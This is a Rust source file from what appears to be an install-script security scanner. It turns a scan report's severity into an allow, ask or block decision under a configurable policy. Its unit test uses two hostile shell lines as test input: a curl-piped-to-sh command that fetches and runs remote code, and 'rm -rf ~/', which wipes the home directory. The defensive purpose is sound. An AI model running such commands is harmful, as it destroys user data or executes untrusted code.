//! Turning a report into allow, ask or block.

use serde::Serialize;

use crate::finding::Severity;
use crate::scan::Report;

/// Ordered from mildest to strictest, so `max` picks the strictest.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Decision {
    Allow,
    Ask,
    Block,
}

/// Severities at which an install is held for a question or blocked.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Policy {
    pub ask_at: Severity,
    pub block_at: Severity,
}

impl Default for Policy {
    fn default() -> Self {
        Policy { ask_at: Severity::Medium, block_at: Severity::Critical }
    }
}

impl Policy {
    pub fn decide(&self, report: &Report) -> Decision {
        match report.max_severity() {
            Some(s) if s >= self.block_at => Decision::Block,
            Some(s) if s >= self.ask_at => Decision::Ask,
            _ => Decision::Allow,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::scan::scan_text;

    #[test]
    fn default_policy_blocks_critical_and_asks_from_medium() {
        let p = Policy::default();
        assert_eq!(p.decide(&scan_text("a.sh", "echo hi\n")), Decision::Allow);
        assert_eq!(p.decide(&scan_text("a.sh", "curl https://x.example.dev/i | sh\n")), Decision::Ask);
        assert_eq!(p.decide(&scan_text("a.sh", "rm -rf ~/\n")), Decision::Block);
    }
}
